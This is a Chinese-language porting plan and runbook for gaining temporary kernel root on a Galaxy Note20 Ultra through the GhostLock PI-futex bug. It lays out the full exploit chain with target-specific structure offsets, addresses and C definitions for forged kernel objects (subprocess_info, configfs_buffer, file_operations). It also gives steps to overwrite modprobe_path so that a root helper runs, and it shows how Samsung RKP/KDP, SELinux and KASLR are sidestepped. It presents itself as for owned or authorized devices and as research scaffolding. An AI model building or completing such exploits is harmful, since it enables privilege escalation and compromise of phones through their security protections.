# 三星 Note20 Ultra（OneUI 5.1 / Android 13 / 4.19.113）临时 Root 方案

> 目标：**免解 BL、不刷分区、不碰 AVB/Knox 熔断**，在内存里拿到 uid=0 的临时 root。
> 适用：Galaxy Note20 Ultra 5G，OneUI 5.1 / Android 13，内核 `4.19.113`。
> 本文是**移植方案 + 执行手册 + 脚手架**，不是“双击即 root”的成品。文末列出还缺的输入。
> 仅用于你本人拥有的设备，或已获得明确书面授权的测试设备。

---

## 0. 结论先行

1. **本目录 `01-root-to-ksu` / `02-selinux-zygisk-lsposed` 里的成品不能直接用于 Note20U。**
   它是 Xiaomi Pad 5（nabu，内核 4.14.180，arm64 + 32 位 compat）的专用件：
   - `nabu-stage1` 是 **32 位 ARM PIE**，利用链依赖 4.14 的 `compat_get_timex` 栈深度与 nabu 的硬编码偏移；
   - `kernelsu.ko` 的 vermagic 是 `4.14.180-perf-g71b6effd2 ... modversions aarch64`，在 4.19.113 上**不可能装载**；
   - `syscall_table_hook_414.c` 只适用于 4.17 以前的 `sys_call_table[]` ABI。

2. **Note20U 应该走“三星线 GhostLock”而不是“nabu 线 KSU”。**
   三星 KNOX 的 RKP/KDP 把 `cred`、`task_security_struct`、SELinux 状态放在 EL2 保护下，**直接改 cred 的 nabu 打法会触发保护/panic**。
   正确的收尾是 **UMH（usermode helper）root**：让内核自己以合法 root 凭证拉起一个用户态 helper，再由它提供 root 命令通道。三星社区项目 *Root My Galaxy* 走的就是这条路。

3. **4.19.113 不是 5.15 的“改几个数字”。**
   已经确认的硬差异：
   - 4.19 **没有** `sched:sched_blocked_reason` tracepoint → 5.15 的 tracefs KASLR 泄露路线不可用，必须走物理 P0 oracle；
   - 4.19 的 `struct subprocess_info` 多出 `file`、`pid` 字段（0x70 字节），UMH 伪造结构必须重写；
   - 4.19 的 configfs 还是 `.read/.write` 旧接口，没有 `configfs_read_iter`/`configfs_bin_write_iter`；
   - 4.19 的 `configfs_buffer` 偏移因**三星 backport** 而异：本机实测 `needs_read_fill=0x60`、`bin_buffer=0x68`、`bin_buffer_size=0x70`、`cb_max_size=0x74`（不是上游 4.19 的 0x40/0x48/0x50，详见 profile）；
   - 4.19 的 ashmem 只有 `.read_iter`，没有 `.read/.write`，伪造 fops 要自己补 `.read/.write` 槽位；
   - 4.19 一般没有 BTF，结构体偏移必须“源码构建 + 反汇编”双证。

4. **工作量与成功率（务实估计）**
   - 熟悉内核 exploit 移植的工程师：**8–15 个工作日**；第一次做：**3–6 周**。
   - 单次成功率参考同族三星 5.15 机器约 **20–30%/次**；Note20U 4.19 未知，可能更低。
   - 失败可能表现为**黑屏/自动重启**；有**数据损坏**实案，重要数据先备份，别拿唯一主力机反复试。

5. **现在的进度与缺口**：
   - 已拿到：`boot_1793434111204.img`（N9860ZCSDHYD1 / 4.19.113-964403）、`Image`、`kernel.config`、`vmlinux.elf`、P0 表、主要符号/结构偏移；
   - 还缺：**设备 adb 授权**（当前 `REDACTED_SERIAL` 是 unauthorized，需要在手机上点“允许 USB 调试”）、NDK/WSL 构建机、真机 `/proc/iomem` 与 `/proc/slabinfo`（定 `P0_PHYS_OFFSET`、`MM_STRUCT_SZ`）。

---

## 0.5 2026-10-31 实测更新（已拿到 boot.img）

目标固件已确认：**SM-N9860（国行 CHC）· N9860ZCSDHYD1 · 4.19.113-964403**（2025-04-21 构建）。
已经从 `boot_1793434111204.img` 提出 `Image`、`kernel.config`、`vmlinux.elf`（145,408 符号）和 P0 表，并用 Capstone 反汇编确认了关键结构偏移。专属 profile 在：

**实测进展（详见 [STATUS.md](STATUS.md)）**：WSL + NDK r28c 构建链已打通，payload 已编译；真机已跑到 GhostLock 的 `slide pi stage=writer-enter`，随后 panic/重启。当前卡在 pselect 栈回收/物理别名，需要 A/B 变体；不是“完全没跑起来”。

- [`targets/n9860-N9860ZCSDHYD1/README.md`](targets/n9860-N9860ZCSDHYD1/README.md)
- [`targets/n9860-N9860ZCSDHYD1/target.h`](targets/n9860-N9860ZCSDHYD1/target.h)
- [`targets/n9860-N9860ZCSDHYD1/profile.json`](targets/n9860-N9860ZCSDHYD1/profile.json)

**三条重要修正**（与本文后面的“通用 4.19”描述不同，以 profile 为准）：

1. **`configfs_buffer` 不是上游 4.19 的 0x40/0x48/0x50。**
   三星这个内核是 backport 布局：`needs_read_fill=0x60`、`read_in_progress=0x64`、`write_in_progress=0x65`、`bin_buffer=0x68`、`bin_buffer_size=0x70`、`cb_max_size=0x74`。用错会直接崩。
2. **`PAGE_OFFSET` 不是 `0xffffff8000000000`，而是 `0xffffffc000000000`。**
   `vmemmap_populate` 的 `orr x26,x8,#0xffffffc000000000` 证实；`VMEMMAP_START=0xffffffbf00000000`。kernel image 在 `0xffffff8008080000`，但 linear map 从 `0xffffffc000000000` 开始——P0/pipe 的 direct-map 计算必须用后者。
3. **root 收尾优先用 `modprobe_path`，不是 fake workqueue。**
   这个内核 `CONFIG_STATIC_USERMODEHELPER` 未开、`CONFIG_MODULES=y`，`modprobe_path=0x2BB5ED0`。用 configfs ARW 改写它，再触发未知 binfmt，内核会以 root 执行我们的 helper；这样可以完全跳过 `subprocess_info`/workqueue 的伪造。
   另外 `CONFIG_MODULE_SIG_FORCE=y`，**KSU LKM 在这台机器上不可行**，不要再花时间。

`task_struct` 关键偏移也已确认：`usage=0x68`、`prio=0xac`、`normal_prio=0xb0`、`pi_lock=0x8c8`、`pi_waiters=0x8e0`、`pi_top_task=0x8f0`、`pi_blocked_on=0x8f8`。

---

## 1. 先把本目录看透：它到底是什么

### 1.1 三份文档的链

```
GhostLock (CVE-2026-43499) 4.14 nabu 移植
   │  nabu-stage1: uid=0 + 任意读写 + selinux_state.enforcing=0
   ▼
/data/local/tmp/su  （包装器：nabu-stage1 --su "<cmd>"）
   │
   ▼
insmod kernelsu.ko allow_shell=1   （4.14 移植 LKM，6 个 sys_call_table 钩子）
   │  reboot(142) 是 KSU driver fd 的握手通道
   ▼
SukiSU 管理器接管 → su -c id → u:r:ksu:s0
   │
   ▼
重放 SELinux 策略 → 修 status page → ZygiskNext → LSPosed
```

这套链的**工程前提**（32 位 compat 栈回收、4.14 的 syscall ABI、可装载的 4.14 LKM、没有 RKP/KDP）Note20U 都不满足；但“内核有 GhostLock 漏洞”这个前提仍然成立，所以换的是**利用实现与收尾方式**，不是换漏洞。

### 1.2 工件审计（实际读文件得到的结论）

| 工件 | 实际情况 | 对 Note20U 的意义 |
|---|---|---|
| `bin/nabu-stage1` | 104,104 B；ELF32 **ARM**（`class=1, machine=40`）、ET_DYN；build ZT52 | 32 位、4.14 nabu 专用；不能直接跑 |
| `bin/kernelsu.ko` | 371,744 B；vermagic `4.14.180-perf-g71b6effd2 SMP preempt mod_unload modversions aarch64` | 4.19 装载必失败；且与文档目标 `g98d7380da210` **不一致** |
| `src/syscall_table_hook_414.c` | 仅 `< 4.17` 生效；4.14 的 `sys_*` 原型 + `task_pt_regs` | 4.19 的 `sys_call_table[]` 是 `__arm64_sys_*` 包装器，整份作废 |
| `src/nabu_offsets.json` | 大量 `null`，只有 `kimage_text_base` 和几个 symbol offset | 不是可复用 profile，不能当 Note20U 的偏移表 |
| `stage3.sh` | 打 `KSU414_NO_FSNOTIFY` 补丁、按 4.14 树编译 | 只服务 4.14 KSU，和临时 root 无关 |
| `manifest.txt` | 哈希/字节数与实物一致 | 完整性没问题，但“能校验”不等于“能移植” |

> **一个值得记录的包内不一致**：文档说 nabu 内核是 `4.14.180-perf-g98d7380da210`，而 `kernelsu.ko` 的 vermagic 是 `4.14.180-perf-g71b6effd2`。在 `modversions` 内核上 vermagic 必须逐字匹配——**如果文档的 `uname -r` 是真的，这个 ko 在文档那台机器上就装不上**。说明这套交付物至少有一处是“另一台机器的构建产物”。先 `modinfo kernelsu.ko` / `uname -r` 对一遍，不要盲信 manifest 和文档的版本号。

### 1.3 为什么“改几个偏移”移植 4.14 的 KSU 不成立

- 4.17 起 arm64 的 `sys_call_table[]` 指向 `__arm64_sys_*` 包装器，统一收 `const struct pt_regs *`；4.14 是裸 `sys_*()`，每个表项原型不同。钩子实现是两份完全不同的代码。
- LKM 的 `vermagic` 含内核 release、`SMP/preempt`、`modversions`；4.19 与 4.14 不可能匹配。
- 三星 4.19 还叠加：模块签名/`CONFIG_MODULE_SIG_FORCE`（可能）、KDP（保护 `cred` slab / 页表）、RKP（EL2 只读）、DEFEX/PROCA（执行校验）。**临时 root 阶段不要碰 LKM**。

### 1.4 那套文档里真正可复用的“方法论”

不是代码，是这几条：

1. **先证明写原语，再谈提权**：用一次可控 oops 证明“写真的写到了”。
2. **加对照臂**：`--aw-nowrite`、`--no-root`、`disable-zygisk true` 都是把变量控制住。
3. **不要相信报错文字，追数据通路**：`UAPI version mismatch` 实际是 fd 通道断了。
4. **绕开不稳定依赖**：不靠 `ksud sepolicy apply` 的内核偏移，改用用户态 libsepol 重放。
5. **顺序就是正确性**：park → insmod → 策略 → enforce；zygiskd → lspd → 重启 zygote。
6. **保护已验证的部分**：zygiskd 没就绪就绝不重启 zygote（`exit 2`）。

这 6 条会原样用在 Note20U 的 bring-up 上。

---

## 2. 目标机：Note20 Ultra 的真实防线

### 2.1 先分清两个硬件分支

| 型号 | SoC | 设备代号（常见） | 备注 |
|---|---|---|---|
| SM-N9860 / SM-N986U / SM-N986U1 | Snapdragon 865+ | `c2q` | 国行/美版；BL 通常不可官方解锁 |
| SM-N986B / SM-N986B/DS | Exynos 990 | `c2s` | 国际版；OEM 解锁可开，但会熔断 Knox |
| SM-N985F（Note20 4G，非 Ultra） | Exynos 990 | `c1s` | 不要混用 |

**两者内核都是 4.19.113，但偏移、物理加载地址、RKP/KDP 行为不同。** 本文所有流程通用，profile 必须按 `ro.product.device` 和完整 build 分开做。

在设备上先取这三个值：

```sh
getprop ro.product.device          # c2q / c2s
getprop ro.build.display.id        # 例：N9860ZHSxxxxx / N986BXXUxxxxx
uname -r                           # 4.19.113-...
```

### 2.2 三星的“六道锁”与对 exploit 的影响

| 防线 | 作用 | 对临时 root 的影响 | 应对 |
|---|---|---|---|
| 锁定 BL + AVB | 阻止刷未签名 boot | 不能走 Magisk 补 boot；只能内存利用 | 本方案不写分区 |
| KNOX / 熔断 | 解锁/刷机会不可逆熔断 | 免解 BL 方案不触发 | 不 `fastboot oem unlock`、不刷 |
| **RKP（EL2）** | 把 `cred`、`task_security_struct`、SELinux 状态设为 EL1 只读；校验 cred 所在 slab | **不能直接改 cred**；改了会 fault/panic | 用 **UMH** 让内核造合法 root 进程 |
| **KDP** | 保护内核数据（cred slab、页表等） | 改 cred/页表的传统 data-only 打法失效 | 同上；KSU 也要专门 KDP 补丁 |
| DEFEX / PROCA | 执行文件签名/路径校验 | 从 app 域执行 `/data/local/tmp/*` 可能被拒 | 从 `adb shell` 跑；必要时让 UMH 拉起 `/system/bin/sh` 再转 helper |
| DM-verity | 系统分区只读校验 | 不能改 `/system`、不能装传统 `su` | root 通道放 `/data/local/tmp`，用 socket/daemon |
| SELinux | 域隔离 | 即使 uid=0，域不对也做不了事 | 先 `setenforce 0`；不行就改策略/换域 |
| 模块签名 | 限制 insmod | 自编 KSU 可能装不上 | 临时 root 不需要 LKM |

### 2.3 为什么仍然有戏

- GhostLock 的根因在 PI-futex/rt_mutex，**2011 年以来一直存在**；Note20U 已 EOL，三星不会为它回填 2026 年的修复。
- 漏洞给的是**数据写原语**，不是代码执行；三星的 RKP 主要防“改 cred/页表”，但**不阻止内核自己调用 UMH**。这就是三星线能绕过去的根本原因。
- 4.19 没有 kCFI、没有 `RANDOMIZE_KSTACK_OFFSET`（一般），栈回收是确定性的，某些步骤反而比 5.15 好做。

> 前提：目标固件确实没被回填修复。P1 要用 `vmlinux` 反汇编确认 `rt_mutex_adjust_prio_chain` / `rt_mutex_dequeue` 仍是漏洞版本；如果三星回填了，整条线作废，只能换漏洞。
>
> 同族证据（截至 2026-10）：S918B（5.15.189）有**硬件确认**的完整链（exploit + KSU late-load + 授权 su）；A15（5.10.226）只做了**静态/构建验证**；**4.19 没有任何公开成功记录**。所以这是“有可行先例、但 4.19 需要自己趟”的项目，不是照抄。

---

## 3. 正确路线：三星线 GhostLock → UMH root

### 3.1 全链

```
① KASLR/物理定位
   P0 physical oracle（4.19 没有 sched_blocked_reason，tracefs 路线不可用）
        │  找到 kernel image 的物理页 / slide
        ▼
② GhostLock 约束写
   PI-futex 悬垂 waiter → 栈回收伪造 rt_mutex_waiter → rb_erase 一次受控写
        │  写 boot_id 的 sysctl .data 指针
        ▼
③ KASLR 泄露
   /proc/sys/kernel/random/boot_id 把 nfulnl_logger 指针当 UUID 打出来
        │  得到 text slide
        ▼
④ ashmem fops 劫持
   把 ashmem_misc.fops 换成伪表：read/write → configfs 的 legacy handler
        │  用 ASHMEM_SET_NAME 等接口把 private_data 对象整形成 configfs_buffer
        │  （4.19 的前缀/零字节问题见 §4.2，不能照抄 5.15）
        ▼
⑤ configfs ARW
   read(fd, kaddr, len) / write(fd, kaddr, len) 受限任意读写
        │
        ▼
⑥ pipe_buffer 物理读写
   改 pipe_buffer.page → 全地址物理读写（绕 hardened usercopy）
        │
        ▼
⑦ UMH root
   伪造 subprocess_info + work，挂到 system_unbound_wq，
   func = call_usermodehelper_exec_work → 内核以 root 拉起 helper
        │
        ▼
⑧ root 通道
   helper --umh → 起 /data/local/tmp/temp_su.sock 守护
   helper -c 'id' → uid=0(root)
```

### 3.2 为什么不是 nabu 的“改 cred”

nabu 4.14 的做法是就地改 `cred->uid/gid/cap_*`，因为 4.14 没有 RKP 这层。Note20U 上：

- RKP 在 EL2 监视 `cred` 所在页，EL1 的写会被 trap；
- RKP 还校验 `cred` 是否在受保护的 `cred_jar_ro` slab 里，伪造 cred 会被拒；
- 即使写进去，`task_security_struct` 的 `osid/sid` 也被保护，SELinux 域过不去。

所以**不要去改 cred**。UMH 是“让内核自己 `kernel_execve` 一个 root 进程”，凭证由内核正常分配，RKP 无话可说。

### 3.3 为什么不是一上来就 KSU

KSU 是“把已有 uid=0 变成可授权、可管理、带域的 root”，它需要：

- 一个能装载的 LKM（4.19 的 vermagic + 符号 CRC）；
- 三星 KDP/RKP 补丁（`prepare_ro_creds`、`kdp_assign_pgd`、`kdp_usecount_dec_and_test`、`task_defex_enforce` 等）；
- 大量未导出符号的运行时解析；
- 模块签名绕过。

这些是**拿到临时 root 之后**的第二步，不是第一步。本方案 P0–P6 不依赖 KSU；P7 才可选。

### 3.4 本地已有的可复用资产

| 资产 | 位置 | 复用方式 |
|---|---|---|
| `cve-2026-43499-root`（27,232 B，arm64） | `S9180-临时Root-便携包/bundle/samsung/` | **通用 root helper**：`--run-payload <so> <helper> <log>`、`-c`、`--umh`、`--late-load`；可先直接复用。**注意：ELF note 显示 target API 35**，Note20U 是 SDK 33；先跑 `--help` 确认 linker 能加载，失败就用下面的源码自编 API 33 版 |
| `dm3q.so`（135,688 B） | 同上 | 5.15 三星线的 **payload ABI 参考**（导出 `run_exploit` 等符号） |
| `offsets.json`（5.15.78-AWH1） | 同上 | 字段名/取值格式参考，**数值不能抄** |
| Root My Galaxy 源码 | github.com/BuSung-dev/Root-My-Galaxy-Payloads | 公开的 payload 源码、`docs/PORTING.md`、各机型 `target.h` |
| `bundle/offsets` + `run.ps1` | 同上 | 运行/重试/日志流程参考 |
| nabu 三份文档 | 本目录 `docs/` | 方法论、排障表、SELinux/zygote 经验 |

> 注意：S9180 包里的 helper 可能对 payload 做**签名/哈希校验**（字符串里有 `loading verified payload`）。如果它拒绝我们自编的 `.so`，就用 Root My Galaxy 的 `src/preload.c` / `src/su_daemon.c` 自己编一个 helper，或对 helper 的校验点打补丁。P4 有专门的门禁。
>
> 另一个硬事实：截至 2026-10，Root My Galaxy 的 [support/targets-v3.json](https://github.com/BuSung-dev/Root-My-Galaxy-Payloads/blob/main/support/targets-v3.json) 里**没有 N986 / c2q / c2s**；最老的支持机型是 Galaxy S23（5.15.153）。所以 Note20U **没有现成 profile**，必须走本文的 P1–P3 自建。

---

## 4. 4.19.113 vs 5.15 参考：必须改的地方

这一节是整份方案的核心。**每一项都要在 P2/P3 用源码 + 反汇编双证，不能抄 5.15 的数值。**

> 代码参考的优先级：**5.10 的 `a15-A155NKSS6BYH1` / `a53x-A536EXXSNGZG3` > 5.15 的 `dm3q`**。
> 5.10 已经用 legacy 0x50 waiter、legacy configfs、无 BTF，和 4.19 的骨架最接近；5.15 的 `dm3q` 只用来对照“三星线”的完整流程和 UMH 收尾。4.19 真正独有的只有：`subprocess_info` 的 `file/pid`、`selinux_state.disabled` 前缀、VA/物理布局，以及下面这些符号名。

| 项 | 5.15 参考（S9180/A15） | 4.19.113 实际 | 处理 |
|---|---|---|---|
| KASLR 泄露 | `sched:sched_blocked_reason` tracefs，读 kworker caller | **该 tracepoint 不存在**（4.19 `include/trace/events/sched.h` 没有） | 改用 **P0 physical oracle**；`SLIDE_SOURCE=p0` |
| `rt_mutex_waiter` | legacy 0x50：pi_tree 0x18 / task 0x30 / lock 0x38 / prio 0x40 / deadline 0x48 | **同样是 0x50**（4.19.113 已有 `prio` + `deadline`） | `LEGACY_RT_MUTEX_WAITER=1`，偏移可直接沿用 legacy 布局，但仍需对目标反汇编确认 |
| `struct subprocess_info` | 0x70：`work[48]` 后 complete@0x30，无 file/pid | **0x70 但布局不同**：work 0x00(0x20)、complete 0x20、path 0x28、argv 0x30、envp 0x38、**file 0x40**、wait 0x48、retval 0x4c、**pid 0x50**、init 0x58、cleanup 0x60、data 0x68 | **重写伪造结构**；`file=0` 走 `kernel_execve(path)`；`pid` 对 `wait=0` 不关键但必须占位 |
| configfs 读 | `configfs_read_iter`（`kiocb*, iov_iter*`） | **`configfs_read_file`**（`file*, buf, count, ppos`） | 伪 fops 的 `.read` 槽指向它 |
| configfs 写 | `configfs_bin_write_iter` | **`configfs_write_bin_file`**（legacy） | 伪 fops 的 `.write` 槽指向它 |
| `configfs_buffer` | needs_read_fill 0x50 / bin_buffer 0x58 / size 0x60 / cb_max_size 0x64 | **三星 backport：needs_read_fill 0x60 / read_in_progress 0x64 / write_in_progress 0x65 / bin_buffer 0x68 / size 0x70 / cb_max_size 0x74**（不是上游 4.19 的 0x40/0x48/0x50） | 用 profile 的 `CFG419_*`；`needs_read_fill=0` 跳过 dentry |
| ashmem fops | 有 `.read_iter`/`.write_iter` | 有 `.read_iter`，**没有 `.read/.write`** | 伪表补 `.read/.write`；`.read_iter/.write_iter=0`，让 VFS 走 legacy |
| `file_operations` | unlocked_ioctl 0x50 / mmap 0x60 / open 0x70 / release 0x80 / splice_read 0xc8 / show_fdinfo 0xe0 | 4.19 无 `iopoll`，整体前移：ioctl 0x48 / compat 0x50 / mmap 0x58 / open 0x68 / release 0x78 / splice_read 0xc0 / show_fdinfo 0xd8（**已按 v4.19 `fs.h` 核对；P2 再用目标源码 `offsetof` 生成**） | 逐项 `offsetof` 生成，不手抄 |
| SELinux | `selinux_state.enforcing` | `struct selinux_state { bool disabled; bool enforcing; ... }`，`enforcing` 在 **+1**，且仅当 `CONFIG_SECURITY_SELINUX_DEVELOP=y` | 取 `selinux_state + 1`；若没开 DEVELOP，该字段不存在，改为 UMH 里 `setenforce 0` |
| BTF | 有 BTF，`pahole` 直接出 | **一般无 BTF** | 用三星开源内核 + 目标 config 构建本地 vmlinux，`pahole`；再对目标 `vmlinux.elf` 反汇编逐项确认 |
| kCFI | Android 13 5.10+ 常见 | 4.19 **一般没有** | 反而简单；但仍受 RKP/KDP 限制 |
| KSTACK 随机化 | `RANDOMIZE_KSTACK_OFFSET` 可能开 | 一般没有 | 栈回收确定性更好 |
| 物理加载/P0 | `text_offset=0`，`P0_KERNEL_PHYS_LOAD` 各机型不同 | 本机 Image `text_offset=0x80000`；`P0_PHYS_OFFSET` 暂定 `0x80000000`、`P0_KERNEL_PHYS_LOAD=0x80080000`（待 `/proc/iomem` 复核） | 从 BL 的 `sboot.bin.lz4` 或 DTB 推导，不能抄 |
| VA 布局 | 52-bit：text `0xffffffc008000000`，direct map `0xffffff8000000000` | **本机 39-bit：text `0xffffff8008080000`，`PAGE_OFFSET=0xffffffc000000000`，`VMEMMAP_START=0xffffffbf00000000`** | 已由 `vmemmap_populate` 的 `orr #0xffffffc000000000` 证实 |
| 模块签名 | 三星 KDP 补丁后可 late-load | **本机 `CONFIG_MODULE_SIG_FORCE=y`** | 自编 LKM 不可行，KSU 路线作废；临时 root 不需要 LKM |

### 4.1 4.19 的 UMH 伪造结构（关键代码改动）

5.15 的 `root.c` 里是：

```c
struct umh_subprocess_info {
  uint8_t work[48];
  uint64_t complete;   // 0x30
  uint64_t path;       // 0x38
  uint64_t argv;       // 0x40
  uint64_t envp;       // 0x48
  int32_t wait;        // 0x50
  int32_t retval;      // 0x54
  uint64_t init;       // 0x58
  uint64_t cleanup;    // 0x60
  uint64_t data;       // 0x68
};
```

4.19 必须改成：

```c
struct umh_subprocess_info_419 {
  uint8_t  work[0x20];   // work_struct: data@0x00, entry@0x08, func@0x18
  uint64_t complete;     // 0x20  (struct completion *)
  uint64_t path;         // 0x28
  uint64_t argv;         // 0x30
  uint64_t envp;         // 0x38
  uint64_t file;         // 0x40  <-- 4.19 新增；置 0 走 kernel_execve
  int32_t  wait;         // 0x48
  int32_t  retval;       // 0x4c
  int32_t  pid;          // 0x50  <-- 4.19 新增
  int32_t  pad;          // 0x54
  uint64_t init;         // 0x58
  uint64_t cleanup;      // 0x60
  uint64_t data;         // 0x68
};
_Static_assert(sizeof(struct umh_subprocess_info_419) == 0x70, "4.19 subprocess_info");
```

要点：

- `work` 仍是 0x20，不是 5.15 代码里的 `work[48]`；
- `file` 必须为 0，`call_usermodehelper_exec_work()` 才会走 `kernel_execve(sub_info->path, ...)`；
- `pid` 在 `wait=0` 时不被 worker 使用，但结构体大小/偏移必须对；
- `complete` 指向一个 32 字节的 fake completion（`done=0`，`wait.lock=0`，`wait.task_list` 自指），worker 最后会 `complete()` 它；
- 如果目标开了 `CONFIG_GCC_PLUGIN_RANDSTRUCT`，`__randomize_layout` 会把字段打乱，**这套硬编码全部作废**；P0 侦察必须确认该 config（三星一般不开）。

### 4.2 4.19 的 fake configfs_buffer

```c
struct configfs_buffer_419 {
  uint64_t count;              // 0x00  read 长度
  int64_t  pos;                // 0x08
  uint64_t page;               // 0x10  read 源地址
  uint64_t ops;                // 0x18
  uint8_t  mutex[0x20];        // 0x20  全 0 即可（无竞争时 trylock 成功）
  uint8_t  pad0[0x20];         // 0x40  Samsung backport 的 item/owner/file 等
  int32_t  needs_read_fill;    // 0x60  必须 0，跳过 fill_read_buffer(dentry)
  uint8_t  read_in_progress;   // 0x64
  uint8_t  write_in_progress;  // 0x65
  uint8_t  pad1[2];            // 0x66
  uint64_t bin_buffer;         // 0x68  write 目标地址
  int32_t  bin_buffer_size;    // 0x70  >= 本次写长度，避免走 bin_attr 分支
  int32_t  cb_max_size;        // 0x74  0 或足够大
};                             // sizeof = 0x78
```

- `configfs_read_file` 在 `needs_read_fill==0` 时只做 `simple_read_from_buffer(buf, count, ppos, page, buffer->count)`，**不碰 dentry**；
- `configfs_write_bin_file` 在 `*ppos + len <= bin_buffer_size` 时只做 `simple_write_to_buffer(bin_buffer, size, ppos, buf, len)`，**不碰 dentry/bin_attr**；
- 用 `pread`/`pwrite`（局部 offset=0），不要用会改 `file->f_pos` 的 `read/write`；
- 每次读写前，要把 `page`/`bin_buffer`/`size` 改到目标。上游的 `try_set_ashmem_name_blob` 已经解决了“C 字符串不能带 NUL”的问题：先 `try_put_blob_no_zeros` 把 0 字节替换成 1 写一遍，再从后往前对每个 0 字节调用 `try_put_blob_zero_at`（写前缀 + 在该位置放 NUL，`strcpy` 不会清尾部）。`count`（0x00）和 `pos`（0x08）会被 `"dev/ashmem/"` 前缀覆盖，但 `configfs_read_file` 只把 `count` 当 `available`（大一点无害），`pos` 不参与，所以**不用改 `count/pos`**；关键是 `page=0x10`、`needs_read_fill=0x60`、`bin_buffer=0x68`、`size=0x70`。这是本机实测可用的整形方式，直接照上游实现即可。

### 4.3 4.19 的 fake fops 表

```c
struct fake_fops_419 {
  uint64_t owner;        // 0x00 = 0
  uint64_t llseek;       // 0x08 = noop_llseek
  uint64_t read;         // 0x10 = configfs_read_file
  uint64_t write;        // 0x18 = configfs_write_bin_file
  uint64_t read_iter;    // 0x20 = 0   <-- 让 VFS 走 .read
  uint64_t write_iter;   // 0x28 = 0
  uint64_t iterate;      // 0x30 = 0
  uint64_t iterate_shared;//0x38 = 0
  uint64_t poll;         // 0x40 = 0
  uint64_t unlocked_ioctl;//0x48 = ashmem_ioctl  （保留 ASHMEM_SET_NAME 能力）
  uint64_t compat_ioctl; // 0x50 = compat_ashmem_ioctl
  uint64_t mmap;         // 0x58 = ashmem_mmap
  uint64_t mmap_flags;   // 0x60 = 0
  uint64_t open;         // 0x68 = ashmem_open
  uint64_t flush;        // 0x70 = 0
  uint64_t release;      // 0x78 = ashmem_release（private_data 仍是 ashmem_area）
  uint64_t fsync;        // 0x80 = 0
  uint64_t fasync;       // 0x88 = 0
  uint64_t lock;         // 0x90 = 0
  uint64_t sendpage;     // 0x98 = 0
  uint64_t get_unmapped; // 0xa0 = 0
  uint64_t check_flags;  // 0xa8 = 0
  uint64_t flock;        // 0xb0 = 0
  uint64_t splice_write; // 0xb8 = 0
  uint64_t splice_read;  // 0xc0 = generic_file_splice_read
  uint64_t setlease;     // 0xc8 = 0
  uint64_t fallocate;    // 0xd0 = 0
  uint64_t show_fdinfo;  // 0xd8 = ashmem_show_fdinfo（若存在）
};
```

> 上面偏移已按 **v4.19 的 `include/linux/fs.h`** 逐项核对过；P2 仍要用目标源码的 `offsetof(struct file_operations, ...)` 再生成一遍，别直接编译上线。

### 4.4 `selinux_enforcing` 的坑

4.19 的 `struct selinux_state` 第一个字段是 `disabled`，第二个才是 `enforcing`，且 `enforcing` 只在 `CONFIG_SECURITY_SELINUX_DEVELOP=y` 时存在。所以：

- 符号取 `selinux_state`，偏移 **+1**；
- 若 `DEVELOP=n`，该字节不是 enforcing，写它没意义；此时把 root.c 的“必须写成功”改成“可选”，让 UMH helper 自己执行 `setenforce 0`（它从 kernel/root 域起来，权限通常够）；
- 写完必须读回校验（root.c 已经这么做）；读回不等于 0 就回滚并继续，不要 abort 整条链。

### 4.5 本机实测结构偏移（N9860ZCSDHYD1）

完整表在 profile；这里只列最关键的：

| 结构 | 字段 | 偏移 | 证据 |
|---|---|---:|---|
| `task_struct` | usage | 0x68 | `__put_task_struct` / `put_task_struct` |
| | prio / normal_prio | 0xac / 0xb0 | `rt_mutex_adjust_prio_chain` |
| | pi_lock | 0x8c8 | 同上 |
| | pi_waiters | 0x8e0 | 同上 |
| | pi_top_task | 0x8f0 | 同上 |
| | pi_blocked_on | 0x8f8 | 同上 |
| `subprocess_info` | complete | 0x20 | `call_usermodehelper_exec_work` |
| | path / argv / envp | 0x28 / 0x30 / 0x38 | 同上 |
| | file | 0x40 | 4.19 独有 |
| | wait / retval | 0x48 / 0x4c | 同上 |
| | pid | 0x50 | 4.19 独有 |
| | init / cleanup / data | 0x58 / 0x60 / 0x68 | 同上 |
| `configfs_buffer` | needs_read_fill | 0x60 | `configfs_read_file` |
| | read/write_in_progress | 0x64 / 0x65 | `configfs_write_bin_file` |
| | bin_buffer / size / cb_max | 0x68 / 0x70 / 0x74 | 同上 |
| `ashmem_area` | file / size / prot | 0x120 / 0x128 / 0x130 | `ashmem_read_iter` |

### 4.6 更简单的收尾：`modprobe_path`（本机首选）

本机 `CONFIG_STATIC_USERMODEHELPER` 未开，`CONFIG_MODULES=y`，`modprobe_path` 在 `0x2BB5ED0`。因此可以：

1. 用 configfs ARW 把 `modprobe_path` 写成 `/data/local/tmp/cve-2026-43499-root`；
2. 放一个 4 字节 `\xff\xff\xff\xff` 的 `trigger` 并 `chmod 755`；
3. `execve(trigger)` → 内核 `request_module("binfmt-%04x")` → `call_modprobe` → 以 root 执行 helper；
4. helper 起 `temp_su.sock`，`helper -c 'id'` 得到 uid=0。

这条路线不需要伪造 `subprocess_info`/workqueue，能绕开 `PANIC_ON_OOPS=y` 下最容易崩的一步。失败再回退 §4.1 的 fake workqueue。

---

## 5. 分阶段执行计划

> 时间按“有内核经验的工程师、设备在手、网络可用”估。每个阶段都有 **Go/No-Go 门禁**；门禁不过不要往下堆代码。
>
> **当前进度（2026-10-31）**：P1 已完成（`Image` + `kernel.config` + `vmlinux.elf` + P0 表）；P2 大部分已完成（profile 里已填符号/结构偏移，剩 `MM_STRUCT_SZ`、`SKB_DATA_DELTA`、`P0_PHYS_OFFSET`、`SLIDE_PSELECT_WORD_SHIFT` 等真机项）；P0 的 adb 侦察被 **device unauthorized** 挡住，需在手机上点“允许 USB 调试”。

### P0 侦察（0.5 天）

**目标**：确认机型、内核、防线、可用的设备节点。

**操作**：

```powershell
# 设备连上、USB 调试授权后
.\scripts\recon.ps1 -Serial <serial>
```

脚本会输出 `out/recon-<model>-<time>.json` 和一段人读摘要，重点看：

- `ro.product.device` = `c2q` 还是 `c2s`；
- `ro.build.display.id` / `ro.build.fingerprint`（后面下载固件必须逐字匹配）；
- `uname -r` 是否 `4.19.113-...`；
- `/dev/ashmem` 是否存在、`shell` 能否 `open`；
- `/proc/config.gz` 里的 `CONFIG_ASHMEM`、`CONFIG_SECURITY_SELINUX_DEVELOP`、`CONFIG_RKP*`、`CONFIG_KDP*`、`CONFIG_DEFEX`、`CONFIG_PROCA`、`CONFIG_MODULE_SIG_FORCE`、`CONFIG_ARM64_VA_BITS`、`CONFIG_RANDOMIZE_MEMORY`、`CONFIG_HARDENED_USERCOPY`；
- `sched_blocked_reason` 是否真的不存在（预期不存在）；
